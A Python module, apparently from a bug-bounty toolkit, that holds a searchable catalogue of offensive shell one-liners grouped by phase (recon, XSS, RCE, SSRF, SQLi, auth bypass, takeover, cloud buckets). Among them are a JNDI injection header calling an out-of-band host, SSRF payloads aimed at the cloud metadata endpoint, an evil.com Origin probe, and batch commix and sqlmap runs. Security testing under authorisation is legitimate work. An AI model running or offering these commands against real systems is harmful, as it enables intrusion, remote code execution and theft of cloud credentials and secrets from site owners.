"""Proven bug-bounty one-liners, grouped by phase.

This is NOT the sift runner catalog. Those are what /run dispatches
automatically. These are the manual recipes the hunter pastes into
a terminal when a /run pass is done and they want to extend with a
targeted probe.

Shape: each entry is (one-line description, shell command). Commands
use placeholders like <TARGET>, <APEX>, <FILE> that the operator
substitutes. Nothing fires here — this module just serves the
catalog to /oneliners.

Curated from PortSwigger Research, hakluke, tomnomnom, ProjectDiscovery
docs, Orwa Atyat, assetnote, and kdairatchi's own wins.
"""

from __future__ import annotations

from dataclasses import dataclass


@dataclass(frozen=True)
class OneLiner:
    phase: str
    purpose: str
    command: str


_ENTRIES: tuple[OneLiner, ...] = (
    # ------------------------------ recon ----------------------------
    OneLiner("recon", "subdomain enum + live-host filter",
             "subfinder -d <APEX> -silent | httpx -silent -mc 200,301,302,401,403 -o live.txt"),
    OneLiner("recon", "assetfinder + dnsx + httpx with tech",
             "assetfinder <APEX> | dnsx -silent -resp-only -a | httpx -silent -title -tech-detect -server"),
    OneLiner("recon", "CT log subdomain pull (no API key)",
             "curl -s 'https://crt.sh/?q=%25.<APEX>&output=json' | jq -r '.[].name_value' | sort -u"),
    OneLiner("recon", "wayback + gau URL harvest",
             "echo <APEX> | waybackurls | tee wayback.txt | gau --threads 20 | anew urls.txt"),
    OneLiner("recon", "dnsgen permutation discovery",
             "subfinder -d <APEX> -silent | dnsgen - | dnsx -silent -resp-only"),
    OneLiner("recon", "origin-IP discovery behind Cloudflare",
             "subfinder -d <APEX> -silent | httpx -silent -ip -no-fallback | grep -vE '104\\.(16|17|18|19|20|21|22|23|24|25|26|27|28|29|30|31)\\.' | sort -u"),
    OneLiner("recon", "favicon-hash fingerprint for origin pivots",
             "echo <TARGET> | httpx -silent -favicon | awk '{print $NF}' | xargs -I{} shodan search 'http.favicon.hash:{}'"),
    OneLiner("recon", "ASN → netblock → active-host sweep",
             "asnmap -d <APEX> -silent | mapcidr -silent | naabu -silent -p 80,443,8080,8443 | httpx -silent"),

    # ------------------------------ js-mining ------------------------
    OneLiner("js-mining", "JS harvest with hakrawler, then LinkFinder",
             "echo <TARGET> | hakrawler -depth 3 -scope yes | grep '\\.js$' | sort -u | while read j; do python3 LinkFinder/linkfinder.py -i \"$j\" -o cli; done"),
    OneLiner("js-mining", "jsattack full pipeline",
             "jsattack all -u <TARGET> --no-banner"),
    OneLiner("js-mining", "secret-dump with trufflehog across JS",
             "waybackurls <APEX> | grep '\\.js$' | parallel -j 10 'curl -s {} -o js/$(basename {})'; trufflehog filesystem js/ --json"),
    OneLiner("js-mining", "sourcemap recovery",
             "jsattack sourcemaps -u <TARGET> --out ./maps"),
    OneLiner("js-mining", "wayback .bak / .old / .zip hunting",
             "waybackurls <APEX> | grep -Ei '\\.(bak|old|sql|zip|tar\\.gz|env|config)$' | httpx -silent -mc 200"),

    # ------------------------------ xss ------------------------------
    OneLiner("xss", "rscan passive (default — no payloads)",
             "rscan '*.<APEX>' --output xss-passive.txt"),
    OneLiner("xss", "gf-xss filter → dalfox pipe",
             "gau <APEX> | gf xss | qsreplace 'FUZZ' | dalfox pipe --silence --skip-bav"),
    OneLiner("xss", "DOM XSS sink search in bundles",
             "jsattack sinks -u <TARGET>"),
    OneLiner("xss", "reflected param reflection probe (manual)",
             "cat urls-params.txt | qsreplace 'canary123xss' | httpx -silent -mr 'canary123xss' -title"),

    # ------------------------------ rce ------------------------------
    OneLiner("rce", "commix batch against gf-rce candidates",
             "gf rce urls.txt | sort -u | commix --batch -m /dev/stdin"),
    OneLiner("rce", "nuclei RCE/CVE sweep (medium+)",
             "nuclei -l live-hosts.txt -tags rce,cmdi,ssti -severity medium,high,critical -jsonl -o nuclei-rce.jsonl"),
    OneLiner("rce", "interactsh OOB primitive for blind RCE",
             "interactsh-client -o oob.log &  # then curl -H 'User-Agent: ${jndi:ldap://PAYLOAD.oast.pro/x}' <TARGET>"),

    # ------------------------------ ssrf -----------------------------
    OneLiner("ssrf", "nuclei ssrf templates against live-hosts",
             "nuclei -l live-hosts.txt -tags ssrf -jsonl -o nuclei-ssrf.jsonl"),
    OneLiner("ssrf", "gf-ssrf + qsreplace OOB payload",
             "gau <APEX> | gf ssrf | qsreplace 'http://PAYLOAD.oast.pro' | httpx -silent -status-code"),
    OneLiner("ssrf", "cloud-metadata hit candidates (IMDSv1)",
             "gau <APEX> | gf ssrf | qsreplace 'http://169.254.169.254/latest/meta-data/' | httpx -silent -title"),

    # ------------------------------ sqli -----------------------------
    OneLiner("sqli", "sqlmap batch against urls-params",
             "sqlmap -m urls-params.txt --batch --random-agent --risk=1 --level=1"),
    OneLiner("sqli", "nosqli-scanner against JSON APIs",
             "python3 nosqli_scanner.py -l live-hosts.txt"),

    # ------------------------------ lfi ------------------------------
    OneLiner("lfi", "gf-lfi filter → nuclei lfi payloads",
             "gau <APEX> | gf lfi | nuclei -tags lfi,traversal -jsonl"),

    # ------------------------------ auth-bypass ----------------------
    OneLiner("auth-bypass", "401/403 bypass sweep",
             "cat endpoints.txt | python3 byp4xx.py -l /dev/stdin -o bypass.json"),
    OneLiner("auth-bypass", "method tampering + header tricks",
             "ffuf -w methods.txt:METHOD -X METHOD -u <TARGET>/admin -mc 200,301"),

    # ------------------------------ idor -----------------------------
    OneLiner("idor", "two-account diff (gori capture before)",
             "gori list_history | jq '.flows[] | select(.user_id==\"A\")' > A.json;  jq '...B...' > B.json;  diff <(jq -S . A.json) <(jq -S . B.json)"),

    # ------------------------------ subdomain-takeover --------------
    OneLiner("subdomain-takeover", "nuclei takeover templates",
             "nuclei -l subdomains.txt -tags takeover -jsonl -o nuclei-takeover.jsonl"),
    OneLiner("subdomain-takeover", "dnsx CNAME extraction for suspicious vendors",
             "dnsx -l subdomains.txt -cname -resp-only | grep -Ei '(github.io|herokuapp|s3\\.amazonaws|azurewebsites|cloudapp|cargocollective)'"),

    # ------------------------------ cors-misconfig ------------------
    OneLiner("cors-misconfig", "credentials + reflected Origin probe",
             "cat urls.txt | while read u; do curl -s -H 'Origin: https://evil.com' -I \"$u\" | grep -i 'access-control'; done"),

    # ------------------------------ cve-match -----------------------
    OneLiner("cve-match", "nuclei medium+ against live hosts",
             "nuclei -l live-hosts.txt -severity medium,high,critical -jsonl -o nuclei.jsonl -silent"),
    OneLiner("cve-match", "wpscan vuln-API for WordPress targets",
             "wpscan --url <TARGET> --api-token $WPSCAN_TOKEN --enumerate vp,vt -o wpscan.txt"),
    OneLiner("cve-match", "vulnx + searchsploit cross-check",
             "nuclei -l live-hosts.txt -jsonl | jq -r '.info.classification.cve-id[]' | sort -u | while read cve; do searchsploit \"$cve\" --json; done"),

    # ------------------------------ cloud-bucket --------------------
    OneLiner("cloud-bucket", "lazys3 brand sweep",
             "python3 lazys3/lazys3.py <APEX>"),
    OneLiner("cloud-bucket", "S3 bucket bruteforce + ACL check",
             "echo <APEX> | awk -F. '{print $1}' | ./s3bucketfindbywebname.sh"),

    # ------------------------------ mobile-app ----------------------
    OneLiner("mobile-app", "APK → endpoints + secrets",
             "jsattack mobile -f apks.txt --out apk-intel.json"),

    # ------------------------------ fingerprint ---------------------
    OneLiner("fingerprint", "httpx tech + title + server + IP + ASN",
             "httpx -l live-hosts.txt -silent -title -tech-detect -server -ip -asn -json -o fp.json"),
    OneLiner("fingerprint", "favicon hash → Shodan origin lookup",
             "httpx -u <TARGET> -favicon -silent | awk '{print $2}' | xargs -I{} echo 'http.favicon.hash:{}'"),

    # ------------------------------ report-draft --------------------
    OneLiner("report-draft", "PoC HAR → curl-only replay",
             "jq -r '.log.entries[] | .request.url' poc.har | head -5"),
)


def all_entries() -> tuple[OneLiner, ...]:
    return _ENTRIES


def by_phase() -> dict[str, list[OneLiner]]:
    out: dict[str, list[OneLiner]] = {}
    for e in _ENTRIES:
        out.setdefault(e.phase, []).append(e)
    return out


def search(query: str) -> list[OneLiner]:
    q = query.lower().strip()
    if not q:
        return list(_ENTRIES)
    return [
        e for e in _ENTRIES
        if q in e.phase.lower()
        or q in e.purpose.lower()
        or q in e.command.lower()
    ]
